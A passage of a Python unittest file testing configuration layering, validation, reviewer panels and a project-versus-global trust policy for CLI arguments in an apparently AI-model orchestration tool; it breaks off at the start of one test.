"""Configuration layering, validation and reviewer management."""

from __future__ import annotations

import os
import subprocess
import sys
import unittest
from types import SimpleNamespace
from typing import Any, ClassVar, Dict, List
from unittest import mock

from helpers import IsolatedCase, make_dir_link, present, remove_link

from orchestra import config as config_mod
from orchestra import (
    config_keys,
    config_layers,
    config_paths,
    config_reviewers,
    config_seats,
    config_trust,
    config_validation,
    providers,
)
from orchestra import config_policy as policy_mod
from orchestra import ledger as ledger_mod
from orchestra import presets as presets_mod
from orchestra.providers.base import Provider

DESIGN_DEFAULTS = {
    "ask_questions": False,
    "max_question_rounds": 2,
    "resume": {"max_age_seconds": 3600, "max_context_tokens": None},
}

#: Preset standard's panel with Claude alone installed.
CLAUDE_FIT = ["claude-general", "claude-general-2", "claude-security", "claude-test"]


class TestDefaults(IsolatedCase):
    def test_no_config_falls_back_to_builtin_defaults(self):
        loaded = config_mod.load(self.project)
        self.assertFalse(loaded.exists)
        self.assertTrue(loaded.used_defaults)
        self.assertEqual(loaded.role("orchestrator")["model"]["family"], "sonnet")
        self.assertEqual(loaded.role("architect")["model"]["family"], "opus")
        self.assertEqual(loaded.role("implementer")["model"]["family"], "opus")
        self.assertEqual(loaded.role("review_fixer")["model"]["family"], "opus")
        self.assertEqual(len(loaded.reviewers()), 4)

    def test_defaults_never_pin_a_dated_model_id(self):
        from orchestra import presets

        text = str(config_mod.default_config())
        self.assertNotIn("id", config_mod.default_config()["implementer"]["model"])
        for name in presets.NAMES:
            for installed in ([], ["claude"], ["codex"], ["claude", "codex"]):
                values = presets.expand(name, installed).values
                text += str(values)
                specs = [values[role] for role in config_mod.KNOWN_ROLES]
                specs.extend(values["reviewers"])
                for spec in specs:
                    self.assertNotIn("id", spec["model"], (name, installed))
                    self.assertEqual(spec["model"]["version"], "latest")
        for token in ("2026", "2025", "-2024"):
            self.assertNotIn(token, text)

    def test_defaults_are_valid(self):
        self.assertEqual(config_mod.validate(config_mod.default_config()), [])

    def test_only_the_default_codex_seat_sets_an_effort(self):
        data = config_mod.default_config()
        specs = [data[role] for role in config_mod.KNOWN_ROLES] + data["reviewers"]
        efforts = [(spec["provider"], spec["model"]["effort"]) for spec in specs if "effort" in spec["model"]]
        self.assertEqual(efforts, [("codex", "high")])

    def test_the_design_review_is_on_by_default(self):
        design = config_mod.default_config()["review"]["design"]
        self.assertEqual(design, {"enabled": True, "max_iterations": 2})

    def test_design_settings_are_filled_in_for_a_config_that_omits_them(self):
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  max_review_iterations: 1\n")
        loaded = config_mod.load(self.project)
        settings = loaded.design_review_settings()
        # The fitted design panel rides along under the same key.
        settings.pop("reviewers")
        self.assertEqual(settings, {"enabled": True, "max_iterations": 2})

    def test_the_design_review_mode_is_on_or_off(self):
        """Null is the default, on, and so is the old `auto`; anything else is a truth test."""
        cases = [
            (True, "on"),
            (False, "off"),
            ("auto", "on"),
            (" Auto", "on"),
            ("AUTO ", "on"),
            (None, "on"),
            ("true", "on"),
            ("yes", "on"),
            (1, "on"),
            (0, "off"),
            ("", "off"),
        ]
        for value, mode in cases:
            with self.subTest(value=value):
                self.assertEqual(config_mod.design_review_mode(value), mode)

    def test_the_design_settings_are_filled_in_for_a_config_that_omits_them(self):
        self.write(".dev-orchestra.yaml", "version: 1\n")
        self.assertEqual(config_mod.load(self.project).design_settings(), DESIGN_DEFAULTS)

    def test_an_empty_removed_approval_setting_is_no_problem(self):
        """`require_approval:` with no value parses as null, which sets nothing."""
        self.write(".dev-orchestra.yaml", "version: 1\ndesign:\n  require_approval:\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.validate(loaded.data), [])
        self.assertEqual(loaded.design_settings(), DESIGN_DEFAULTS)

    def test_the_removed_approval_setting_is_refused(self):
        data = config_mod.default_config()
        for value in (True, False, "auto"):
            data["design"] = {"require_approval": value}
            with self.subTest(value=value):
                self.assertEqual(config_mod.validate(data), [config_trust.APPROVAL_REMOVED])
        # Said once, not as an unknown key too.
        layer = {"design": {"require_approval": True}}
        self.assertEqual(config_mod.unknown_key_warnings(layer, layer), [])
        data["design"] = 3
        self.assertIn("design: must be a mapping", config_mod.validate(data))

    def test_the_resume_limits_must_be_integers(self):
        data = config_mod.default_config()
        age_problem = "design.resume.max_age_seconds: must be a non-negative integer or null"
        for age in ("1h", -1, True):
            data["design"]["resume"] = {"max_age_seconds": age}
            with self.subTest(max_age_seconds=age):
                self.assertIn(age_problem, config_mod.validate(data))
        cap_problem = "design.resume.max_context_tokens: must be a positive integer or null"
        for cap in ("big", 0, False):
            data["design"]["resume"] = {"max_context_tokens": cap}
            with self.subTest(max_context_tokens=cap):
                self.assertIn(cap_problem, config_mod.validate(data))
        data["design"]["resume"] = 3
        self.assertIn("design.resume: must be a mapping", config_mod.validate(data))

    def test_one_resume_limit_keeps_the_other_default(self):
        self.write(".dev-orchestra.yaml", "version: 1\ndesign:\n  resume:\n    max_context_tokens: 50000\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.validate(loaded.data), [])
        self.assertEqual(
            loaded.design_settings()["resume"], {"max_age_seconds": 3600, "max_context_tokens": 50000}
        )

    def test_one_design_setting_alone_keeps_the_resume_defaults(self):
        config_mod.write_config_file(
            config_mod.global_config_path(), {"version": 1, "design": {"ask_questions": True}}
        )
        settings = config_mod.load(self.project).design_settings()
        self.assertIs(settings["ask_questions"], True)
        self.assertEqual(settings["resume"], DESIGN_DEFAULTS["resume"])

    def test_the_stale_notice_threshold_must_be_a_non_negative_integer(self):
        problem = "workspace.stale_notice_days: must be a non-negative integer or null (0 = off)"
        for value in (-1, "30", True):
            data = config_mod.default_config()
            data["workspace"]["stale_notice_days"] = value
            with self.subTest(stale_notice_days=value):
                self.assertIn(problem, config_mod.validate(data))
        for value in (0, 30, 36500, None):
            data = config_mod.default_config()
            data["workspace"]["stale_notice_days"] = value
            with self.subTest(stale_notice_days=value):
                self.assertEqual([p for p in config_mod.validate(data) if p.startswith("workspace.")], [])

    def test_the_stale_notice_threshold_has_a_ceiling(self):
        """Commands load unvalidated, so an unbounded number would reach all of them."""
        self.assertEqual(config_mod.STALE_NOTICE_MAX_DAYS, 36500)
        problem = "workspace.stale_notice_days: must be 36500 or less (100 years)"
        for value in (36501, 10**9):
            data = config_mod.default_config()
            data["workspace"]["stale_notice_days"] = value
            with self.subTest(stale_notice_days=value):
                self.assertIn(problem, config_mod.validate(data))
        data = config_mod.default_config()
        data["workspace"]["stale_notice_days"] = 36500
        self.assertNotIn(problem, config_mod.validate(data))

    def test_a_null_workspace_block_is_absent(self):
        """`workspace:` with no value validated before the setting existed, and still does."""
        self.write(".dev-orchestra.yaml", "version: 1\nworkspace:\n")
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual([p for p in config_mod.validate(loaded.data) if p.startswith("workspace")], [])
        self.assertTrue(loaded.workspace_dir(self.project).endswith(".ai"))
        default = config_mod.default_config()["workspace"]["stale_notice_days"]
        self.assertEqual(loaded.stale_notice_days(), default)
        data = config_mod.default_config()
        data["workspace"] = 3
        self.assertIn("workspace: must be a mapping", config_mod.validate(data))

    def test_the_stale_notice_defaults_to_thirty_days(self):
        default = config_mod.default_config()["workspace"]["stale_notice_days"]
        self.assertEqual(default, 30)
        self.assertEqual(config_mod.load(self.project).stale_notice_days(), default)
        for value in ("null", '"30"', "-1", "36501"):
            self.write(".dev-orchestra.yaml", "version: 1\nworkspace:\n  stale_notice_days: %s\n" % value)
            loaded = config_mod.load(self.project, validate_result=False)
            with self.subTest(stale_notice_days=value):
                self.assertEqual(loaded.stale_notice_days(), default)
        for value, expected in (("0", 0), ("36500", 36500)):
            self.write(".dev-orchestra.yaml", "version: 1\nworkspace:\n  stale_notice_days: %s\n" % value)
            with self.subTest(stale_notice_days=value):
                self.assertEqual(config_mod.load(self.project).stale_notice_days(), expected)

    def test_the_context_budget_refuses_nothing_anyone_has_recorded(self):
        """400,000 chars is four times the largest prompt this repository has
        recorded, so shipping it changes no existing workflow."""
        context = config_mod.default_config()["review"]["context"]
        self.assertEqual(
            {key: context[key] for key in ("max_chars", "inline_chars")},
            {"max_chars": 400_000, "inline_chars": 400_000},
        )

    def test_surrounding_context_ships_off_with_a_cap_that_did_not_raise_cost(self):
        """Off by default; 15,000 is the cap measured to leave the cost per run unchanged."""
        context = config_mod.default_config()["review"]["context"]
        self.assertEqual(context["surrounding"], "none")
        self.assertEqual(context["surrounding_chars"], 15_000)

    def test_the_surrounding_mode_accepts_none_enclosing_null_and_false(self):
        for value in ("none", "enclosing", "Enclosing", None, False):
            data = config_mod.default_config()
            data["review"]["context"]["surrounding"] = value
            problems = [p for p in config_mod.validate(data) if "review.context" in p]
            self.assertEqual(problems, [], value)

    def test_the_surrounding_mode_refuses_true_and_unknown_values(self):
        for value in (True, "window", 3):
            data = config_mod.default_config()
            data["review"]["context"]["surrounding"] = value
            self.assertIn(
                "review.context.surrounding: must be one of enclosing, none, or null",
                config_mod.validate(data),
                value,
            )

    def test_a_surrounding_cap_of_zero_is_rejected(self):
        data = config_mod.default_config()
        data["review"]["context"]["surrounding_chars"] = 0
        self.assertTrue(any("review.context.surrounding_chars" in p for p in config_mod.validate(data)))
        data["review"]["context"]["surrounding_chars"] = None
        self.assertFalse(any("review.context.surrounding_chars" in p for p in config_mod.validate(data)))

    def test_context_settings_are_filled_in_for_a_config_that_omits_them(self):
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  max_review_iterations: 1\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.context_settings()["max_chars"], 400_000)
        self.assertEqual(loaded.context_settings()["inline_chars"], 400_000)

    def test_an_explicit_null_budget_means_the_default_not_no_limit(self):
        """`null` means "use the default" here because that is what it means
        on `review.max_findings` next door. What it must not mean is "no
        limit": that reading is for a config written before the setting
        existed, and a file naming the key is not one."""
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  context:\n    max_chars: null\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.context_settings()["max_chars"], 400_000)

    def test_an_explicit_null_inline_limit_means_the_default_too(self):
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  context:\n    inline_chars: null\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.context_settings()["inline_chars"], 400_000)

    def test_naming_one_context_limit_keeps_the_other(self):
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  context:\n    inline_chars: 50000\n")
        settings = config_mod.load(self.project).context_settings()
        self.assertEqual(settings["inline_chars"], 50_000)
        self.assertEqual(settings["max_chars"], 400_000)

    def test_naming_one_design_setting_keeps_the_other(self):
        """`review_settings` updates shallowly, which would drop
        `max_iterations` and refuse the first round."""
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  design:\n    enabled: true\n")
        settings = config_mod.load(self.project).design_review_settings()
        self.assertTrue(settings["enabled"])
        self.assertEqual(settings["max_iterations"], 2)


class TestLayering(IsolatedCase):
    def test_global_config_is_used(self):
        path = config_mod.global_config_path()
        data = config_mod.default_config()
        data["implementer"]["model"]["family"] = "sonnet"
        config_mod.write_config_file(path, data)

        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.global_path, path)
        self.assertEqual(loaded.role("implementer")["model"]["family"], "sonnet")

    def test_project_override_wins_over_global(self):
        config_mod.write_config_file(config_mod.global_config_path(), config_mod.default_config())
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\nimplementer:\n  provider: codex\n"
            "  model:\n    family: recommended-coding\n    version: latest\n",
        )
        loaded = config_mod.load(self.project)
        self.assertIsNotNone(loaded.project_path)
        self.assertEqual(loaded.role("implementer")["provider"], "codex")
        # Untouched roles still come from the global layer.
        self.assertEqual(loaded.role("architect")["provider"], "claude")

    def test_project_override_replaces_the_whole_reviewer_list(self):
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\nreviewers:\n  - id: only-one\n    provider: mock\n    role: security\n",
        )
        loaded = config_mod.load(self.project)
        self.assertEqual([r["id"] for r in loaded.reviewers()], ["only-one"])

    def test_a_file_saved_with_a_bom_keeps_its_first_key(self):
        """Notepad and PowerShell 5 start a UTF-8 file with a BOM (#276)."""
        for name, text in (
            (".dev-orchestra.yaml", "review:\n  max_review_iterations: 5\nversion: 1\n"),
            (".dev-orchestra.json", '{"review": {"max_review_iterations": 5}, "version": 1}\n'),
        ):
            with self.subTest(name=name):
                path = os.path.join(self.project, name)
                with open(path, "wb") as handle:
                    handle.write(b"\xef\xbb\xbf" + text.encode("utf-8"))
                try:
                    self.assertEqual(
                        config_mod.read_config_file(path),
                        {"review": {"max_review_iterations": 5}, "version": 1},
                    )
                    loaded = config_mod.load(self.project)
                    self.assertEqual(loaded.code_max_iterations(), 5)
                finally:
                    os.remove(path)

    def test_project_config_is_found_from_a_subdirectory(self):
        self.write(".dev-orchestra.yaml", "version: 1\n")
        nested = os.path.join(self.project, "a", "b")
        os.makedirs(nested)
        self.assertEqual(os.path.dirname(present(config_mod.find_project_config(nested))), self.project)

    def test_search_stops_at_the_git_root(self):
        self.init_git_repo()
        outside = os.path.join(self.tmp, ".dev-orchestra.yaml")
        with open(outside, "w", encoding="utf-8") as handle:
            handle.write("version: 1\n")
        self.assertIsNone(config_mod.find_project_config(self.project))

    def test_search_stops_at_a_worktree_or_submodule_root(self):
        """There `.git` is a file, not a directory, and it is the root all the same."""
        with open(os.path.join(self.project, ".git"), "w", encoding="utf-8") as handle:
            handle.write("gitdir: /elsewhere/.git/worktrees/project\n")
        outside = os.path.join(self.tmp, ".dev-orchestra.yaml")
        with open(outside, "w", encoding="utf-8") as handle:
            handle.write("version: 1\n")
        nested = os.path.join(self.project, "src")
        os.makedirs(nested)
        self.assertIsNone(config_mod.find_project_config(nested))
        self.write(".dev-orchestra.yaml", "version: 1\n")
        self.assertEqual(os.path.dirname(present(config_mod.find_project_config(nested))), self.project)
        # The same walk names the repository root, which the reply-language hooks use.
        self.assertEqual(config_mod.repository_root(nested), self.project)

    def test_repository_root_is_none_outside_a_repository(self):
        nested = os.path.join(self.project, "src")
        os.makedirs(nested)
        found = config_mod.repository_root(nested)
        # The temporary directory may itself sit inside a checkout; never below it.
        self.assertTrue(found is None or not found.startswith(self.project), found)

    def test_search_stops_at_a_dangling_git_symlink(self):
        """Even a `.git` link that points nowhere marks the root."""
        try:
            os.symlink(os.path.join(self.tmp, "missing-git-dir"), os.path.join(self.project, ".git"))
        except (OSError, NotImplementedError) as exc:
            self.skipTest("symlinks are unavailable here: %s" % exc)
        outside = os.path.join(self.tmp, ".dev-orchestra.yaml")
        with open(outside, "w", encoding="utf-8") as handle:
            handle.write("version: 1\n")
        nested = os.path.join(self.project, "src")
        os.makedirs(nested)
        self.assertIsNone(config_mod.find_project_config(nested))

    def test_empty_config_file_is_tolerated(self):
        self.write(".dev-orchestra.yaml", "")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.role("orchestrator")["provider"], "claude")


class TestReadOnlyRawArgs(IsolatedCase):
    """Where a read-only run's `options.args` came from, and what is said about it."""

    def write_global(self, text):
        path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("version: 1\n" + text)

    def write_project(self, text):
        self.write(".dev-orchestra.yaml", "version: 1\n" + text)

    def entries(self, loaded):
        return {entry.label: entry for entry in policy_mod.read_only_raw_args(loaded)}

    def test_layer_of_names_the_file_that_set_the_key(self):
        self.write_global('architect:\n  options:\n    args: ["--add-dir", "g"]\n')
        self.write_project('orchestrator:\n  options:\n    args: ["--add-dir", "p"]\n')
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.layer_of("orchestrator.options.args"), "project")
        self.assertEqual(loaded.layer_of("architect.options.args"), "global")
        self.assertEqual(loaded.layer_of("implementer.options.args"), "default")

    def test_a_project_mapping_without_args_leaves_them_global(self):
        """Mappings merge key by key, so the args are still the global file's."""
        self.write_global('architect:\n  options:\n    args: ["--add-dir", "g"]\n')
        self.write_project("architect:\n  options:\n    permission_mode: plan\n")
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual(loaded.layer_of("architect.options.args"), "global")
        self.assertEqual(self.entries(loaded)["architect"].args, ["--add-dir", "g"])

    def test_reviewer_paths_are_understood(self):
        self.write_project(
            'reviewers:\n  - id: mine\n    provider: mock\n    options:\n      args: ["--add-dir", "x"]\n'
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.layer_of("reviewers[0].options.args"), "project")
        entry = self.entries(loaded)["reviewers[0]"]
        self.assertEqual(
            (entry.reviewer_id, entry.display, entry.layer), ("mine", "reviewer mine", "project")
        )

    def test_a_tier_with_options_owns_its_args(self):
        self.write_global('architect:\n  options:\n    args: ["--add-dir", "g"]\n')
        self.write_project(
            "architect:\n  model_tiers:\n"
            '    light:\n      options:\n        args: ["--add-dir", "p"]\n'
            "    other:\n      model:\n        family: sonnet\n"
        )
        entries = self.entries(config_mod.load(self.project))
        self.assertEqual(entries["architect.model_tiers.light"].layer, "project")
        self.assertEqual(entries["architect.model_tiers.light"].display, "architect (tier light)")
        # No options of its own: it inherits the role's, and their layer.
        self.assertEqual(entries["architect.model_tiers.other"].layer, "global")
        self.assertEqual(entries["architect.model_tiers.other"].args, ["--add-dir", "g"])
        self.assertEqual(entries["architect"].layer, "global")

    def test_a_tier_name_with_a_dot_is_still_the_projects(self):
        """The name is one key, not a path: splitting it would label the args ``default``."""
        self.write_project(
            'architect:\n  model_tiers:\n    light.v2:\n      options:\n        args: ["--add-dir", "p"]\n'
        )
        loaded = config_mod.load(self.project)
        label = "architect.model_tiers.light.v2"
        self.assertEqual(self.entries(loaded)[label].layer, "project")
        self.assertEqual(list(policy_mod.project_raw_arg_refusals(loaded)), [label])

    def test_project_args_are_refused_whatever_they_are(self):
        self.write_project(
            'architect:\n  options:\n    args: ["--add-dir", "../x"]\n'
            'implementer:\n  options:\n    args: ["--tools", "default"]\n'
            'reviewers:\n  - id: mine\n    provider: claude\n    options:\n      args: ["--add-dir", "x"]\n'
        )
        loaded = config_mod.load(self.project)
        refusals = policy_mod.project_raw_arg_refusals(loaded)
        self.assertEqual(sorted(refusals), ["architect", "reviewers[0]"])
        self.assertIn("set in the project config (.dev-orchestra.yaml)", refusals["architect"])
        self.assertNotIn("../x", refusals["architect"])
        self.assertEqual(list(policy_mod.reviewer_raw_arg_refusals(loaded)), ["mine"])

    def test_global_args_are_allowed_when_the_adapter_accepts_them(self):
        self.write_global('architect:\n  options:\n    args: ["--add-dir", "../x"]\n')
        loaded = config_mod.load(self.project)
        self.assertEqual(policy_mod.project_raw_arg_refusals(loaded), {})
        self.assertEqual(policy_mod.read_only_arg_warnings(loaded), [])

    def test_warnings_cover_both_layers_and_skip_implement_roles(self):
        self.write_global(
            'architect:\n  options:\n    args: ["--permission-mode", "acceptEdits"]\n'
            'implementer:\n  options:\n    args: ["--tools", "default"]\n'
        )
        self.write_project('orchestrator:\n  options:\n    args: ["--add-dir", "x"]\n')
        warnings = policy_mod.read_only_arg_warnings(config_mod.load(self.project))
        self.assertEqual(len(warnings), 3, warnings)
        self.assertTrue(warnings[0].startswith("orchestrator: options.args is set in the project config"))
        expected = "architect: read-only run: '--permission-mode' (token 1 of 2 in options.args)"
        self.assertIn(expected, warnings[1])
        self.assertNotIn("acceptEdits", " ".join(warnings))
        self.assertFalse(any(w.startswith("implementer") for w in warnings))

    def test_warnings_come_in_a_fixed_order(self):
        """Seat-walk refusals, then write refusals, then each global entry's problems."""
        self.write_global('architect:\n  options:\n    args: ["--permission-mode", "acceptEdits"]\n')
        self.write_project(
            'orchestrator:\n  options:\n    args: ["--add-dir", "x"]\n'
            "implementer:\n  provider: claude\n  model:\n    family: opus\n"
            "  options:\n    permission_mode: acceptEdits\n"
        )
        warnings = policy_mod.read_only_arg_warnings(config_mod.load(self.project))
        # The global args are two tokens, so the architect has two problems.
        raw = (
            "architect: read-only run: %s (token %d of 2 in options.args) is not accepted; "
            "read-only claude runs accept only --add-dir <path>"
        )
        self.assertEqual(
            warnings,
            [
                "orchestrator: options.args is set in the project config (.dev-orchestra.yaml); read-only "
                "roles take raw arguments only from the global config or from --extra",
                "implementer: options.permission_mode / options.tools / options.args is set in the project "
                "config (.dev-orchestra.yaml); on claude the permission bypass and raw arguments are taken "
                "only from the global config or from --extra",
                raw % ("'--permission-mode'", 1),
                raw % ("a bare value", 2),
            ],
        )

    def test_the_write_refusal_asks_the_policys_provider_lookup(self):
        """A test replaces ``config_policy.get_provider``, as it does
        ``review_fanout.get_provider``, and the refusal follows it."""
        self.write_project(
            "implementer:\n  provider: claude\n  model:\n    family: opus\n"
            "  options:\n    permission_mode: acceptEdits\n"
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(list(policy_mod.project_write_refusals(loaded)), ["implementer"])
        with mock.patch.object(
            policy_mod, "get_provider", return_value=SimpleNamespace(local_only_options=())
        ):
            self.assertEqual(policy_mod.project_write_refusals(loaded), {})

    def test_none_of_this_makes_load_raise_or_validate_complain(self):
        self.write_global('architect:\n  options:\n    args: ["--permission-mode", "acceptEdits"]\n')
        self.write_project('orchestrator:\n  options:\n    args: ["--add-dir", "x"]\n')
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.validate(loaded.data), [])


class TestValidation(IsolatedCase):
    def test_invalid_provider_is_rejected(self):
        data = config_mod.default_config()
        data["implementer"]["provider"] = "nonexistent"
        problems = config_mod.validate(data)
        self.assertTrue(any("unknown provider" in p for p in problems))

    def test_an_unknown_provider_points_at_the_user_adapter_directory(self):
        data = config_mod.default_config()
        data["implementer"]["provider"] = "mycli"
        problems = config_mod.validate(data)
        expected = "user adapters load from %s" % os.path.join(self.config_home, "providers")
        self.assertTrue(any(expected in p for p in problems), problems)
        self.assertFalse(any("disabled by" in p for p in problems), problems)

    def test_an_unknown_provider_says_when_user_adapters_are_switched_off(self):
        data = config_mod.default_config()
        data["implementer"]["provider"] = "mycli"
        os.environ["DEV_ORCHESTRA2_NO_USER_PROVIDERS"] = "1"
        problems = config_mod.validate(data)
        disabled = "(disabled by DEV_ORCHESTRA2_NO_USER_PROVIDERS)"
        self.assertTrue(any(disabled in p for p in problems), problems)

    def test_referenced_providers_covers_roles_tiers_and_reviewers(self):
        data = config_mod.default_config()
        data["implementer"]["model_tiers"] = {"light": {"provider": "mock"}}
        data["reviewers"] = [config_mod.make_reviewer("mycli-general", "mycli", "default")]
        self.assertEqual(config_mod.referenced_providers(data), ["claude", "mock", "mycli"])

    def test_duplicate_reviewer_id_is_rejected(self):
        data = config_mod.default_config()
        data["reviewers"].append(dict(data["reviewers"][0]))
        problems = config_mod.validate(data)
        self.assertTrue(any("duplicate reviewer id" in p for p in problems))

    def test_zero_reviewers_is_valid(self):
        data = config_mod.default_config()
        data["reviewers"] = []
        self.assertEqual(config_mod.validate(data), [])

    def test_re_review_severities_must_be_a_list_of_known_severities(self):
        """A mistake here used to stop every finding from blocking, unreported (#277)."""

        def problems(value):
            data = config_mod.default_config()
            data["review"]["re_review_severities"] = value
            return config_mod.validate(data)

        for value in (["critical"], ["Critical", "HIGH"], [" medium "], ["low", "critical"], None):
            self.assertEqual(problems(value), [], value)
        choices = "critical, high, medium, low"
        self.assertEqual(
            problems("critical"),
            ["review.re_review_severities: must be a list of %s, or null (got 'critical')" % choices],
        )
        self.assertEqual(
            problems(3), ["review.re_review_severities: must be a list of %s, or null (got 3)" % choices]
        )
        self.assertEqual(
            problems([]),
            ["review.re_review_severities: must name at least one severity; [] would block nothing"],
        )
        self.assertEqual(
            problems(["critical", "crit", 1]),
            [
                "review.re_review_severities[1]: must be one of %s (got 'crit')" % choices,
                "review.re_review_severities[2]: must be one of %s (got 1)" % choices,
            ],
        )

    def test_a_refused_re_review_severities_still_blocks_on_the_default(self):
        """Commands load unvalidated, so the gate reads the default rather than nothing."""
        from orchestra import review as review_mod

        finding = {"id": "F1", "severity": "critical", "triage": "accepted"}
        for value, expected in (
            (None, ("critical", "high")),
            (["Critical"], ("critical",)),
            ([" High ", "medium"], ("high", "medium")),
            ("critical", ("critical", "high")),
            (["Critical", "crit"], ("critical", "high")),
            (["crit"], ("critical", "high")),
            ([], ("critical", "high")),
            (5, ("critical", "high")),
        ):
            data = config_mod.default_config()
            data["review"]["re_review_severities"] = value
            loaded = config_mod.LoadedConfig(data, None, None, True)
            self.assertEqual(loaded.blocking_severities(), expected, value)
            blocking = review_mod.unresolved_blocking({"findings": [finding]}, loaded.blocking_severities())
            self.assertEqual([f["id"] for f in blocking], ["F1"] if "critical" in expected else [], value)
        loaded = config_mod.LoadedConfig({"review": "broken"}, None, None, True)
        self.assertEqual(loaded.blocking_severities(), ("critical", "high"))

    def test_the_iteration_limits_fall_back_to_the_defaults(self):
        """A file naming only ``review.design.enabled``, or no ``review`` at all, keeps both limits."""
        for data in ({"review": {"design": {"enabled": True}}}, {}):
            with self.subTest(data=data):
                loaded = config_mod.LoadedConfig(data, None, None, True)
                self.assertEqual(loaded.code_max_iterations(), 2)
                self.assertEqual(loaded.design_max_iterations(), 2)

    def test_the_iteration_limits_of_a_file_naming_only_design_enabled(self):
        self.write(".dev-orchestra.yaml", "version: 1\nreview:\n  design:\n    enabled: true\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.code_max_iterations(), 2)
        self.assertEqual(loaded.design_max_iterations(), 2)

    def test_review_parallel_must_be_a_boolean(self):
        for value in (True, False, None):
            data = config_mod.default_config()
            data["review"]["parallel"] = value
            self.assertEqual(config_mod.validate(data), [], value)
        for value in ("sometimes", "false", 0, 1):
            data = config_mod.default_config()
            data["review"]["parallel"] = value
            self.assertEqual(
                config_mod.validate(data), ["review.parallel: must be true or false, or null"], value
            )

    def test_pinned_model_without_id_is_rejected(self):
        data = config_mod.default_config()
        data["implementer"]["model"] = {"family": "opus", "version": "pinned"}
        problems = config_mod.validate(data)
        self.assertTrue(any("model.id is missing" in p for p in problems))

    def test_unknown_version_policy_is_rejected(self):
        data = config_mod.default_config()
        data["implementer"]["model"]["version"] = "newest"
        self.assertTrue(any("model.version" in p for p in config_mod.validate(data)))

    def test_wrong_version_is_rejected(self):
        data = config_mod.default_config()
        data["version"] = 99
        self.assertIn("version must be 1 or 2 (got 99)", config_mod.validate(data))
        for accepted in config_mod.ACCEPTED_VERSIONS:
            data["version"] = accepted
            self.assertEqual(config_mod.validate(data), [])

    def test_the_version_of_data_validated_without_layers(self):
        roles_block = {"architect": {"provider": "mock"}}
        cases = (
            ({"version": True}, ["version must be 1 or 2 (got True)"]),
            ({"version": "2"}, ["version must be 1 or 2 (got '2')"]),
            ({"version": None}, ["version must be 1 or 2 (got None)"]),
            ({"version": 1, "roles": roles_block}, ["roles: needs version: 2 (got 1)"]),
            ({"version": 2, "roles": roles_block}, []),
        )
        for changes, expected in cases:
            with self.subTest(changes=changes):
                data = config_mod.default_config()
                data.update(changes)
                if changes["version"] is None:
                    del data["version"]
                problems = [p for p in config_mod.validate(data) if p.startswith(("version", "roles"))]
                self.assertEqual(problems, expected)

    def test_a_non_boolean_design_switch_is_rejected(self):
        def problems(value):
            data = config_mod.default_config()
            data["review"]["design"]["enabled"] = value
            return [p for p in config_mod.validate(data) if p.startswith("review.design")]

        for value in ("yes", "true", 1):
            with self.subTest(value=value):
                self.assertEqual(
                    problems(value), ["review.design.enabled: must be true, false or auto, or null"]
                )
        for value in ("auto", "AUTO ", True, False, None):
            with self.subTest(value=value):
                self.assertEqual(problems(value), [])

    def test_a_context_budget_of_zero_is_rejected(self):
        """Zero would read as "no limit" to `over_context`, which is not what
        anyone writing it means; there is no way to switch the limit off."""
        data = config_mod.default_config()
        data["review"]["context"]["max_chars"] = 0
        self.assertTrue(any("review.context.max_chars" in p for p in config_mod.validate(data)))

    def test_a_non_integer_context_budget_is_rejected(self):
        data = config_mod.default_config()
        data["review"]["context"]["max_chars"] = "400000"
        self.assertTrue(any("review.context.max_chars" in p for p in config_mod.validate(data)))

    def test_an_inline_limit_of_zero_is_rejected(self):
        data = config_mod.default_config()
        data["review"]["context"]["inline_chars"] = 0
        self.assertTrue(any("review.context.inline_chars" in p for p in config_mod.validate(data)))

    def test_a_non_integer_inline_limit_is_rejected(self):
        data = config_mod.default_config()
        data["review"]["context"]["inline_chars"] = "400000"
        self.assertTrue(any("review.context.inline_chars" in p for p in config_mod.validate(data)))

    def test_an_inline_limit_above_the_budget_validates(self):
        """Not a mistake. It says "nothing is ever handed over as a file
        except a round a human forced", which is a thing somebody means."""
        data = config_mod.default_config()
        data["review"]["context"]["inline_chars"] = 900_000
        self.assertEqual([p for p in config_mod.validate(data) if "review.context" in p], [])

    def test_an_inline_limit_below_the_budget_validates(self):
        """Also not a mistake: it is what somebody who will not pay for very
        large prompts writes, and it costs them a `partial` round between the
        two numbers rather than a warning here."""
        data = config_mod.default_config()
        data["review"]["context"]["inline_chars"] = 120_000
        self.assertEqual([p for p in config_mod.validate(data) if "review.context" in p], [])

    def test_context_must_be_a_mapping(self):
        data = config_mod.default_config()
        data["review"]["context"] = []
        self.assertTrue(any("review.context: must be a mapping" in p for p in config_mod.validate(data)))

    def test_design_must_be_a_mapping(self):
        data = config_mod.default_config()
        data["review"]["design"] = []
        self.assertTrue(any("review.design: must be a mapping" in p for p in config_mod.validate(data)))

    def test_load_raises_on_invalid_config(self):
        data = config_mod.default_config()
        data["implementer"]["provider"] = "nope"
        config_mod.write_config_file(config_mod.global_config_path(), data)
        with self.assertRaises(config_mod.ConfigError):
            config_mod.load(self.project)


class TestWholeChangeRecheckValidated(IsolatedCase):
    def test_the_default_is_on(self):
        self.assertIs(config_mod.default_config()["review"]["whole_change_recheck"], True)
        self.assertIs(config_mod.LoadedConfig({}, None, None, True).whole_change_recheck(), True)

    def test_it_must_be_a_boolean(self):
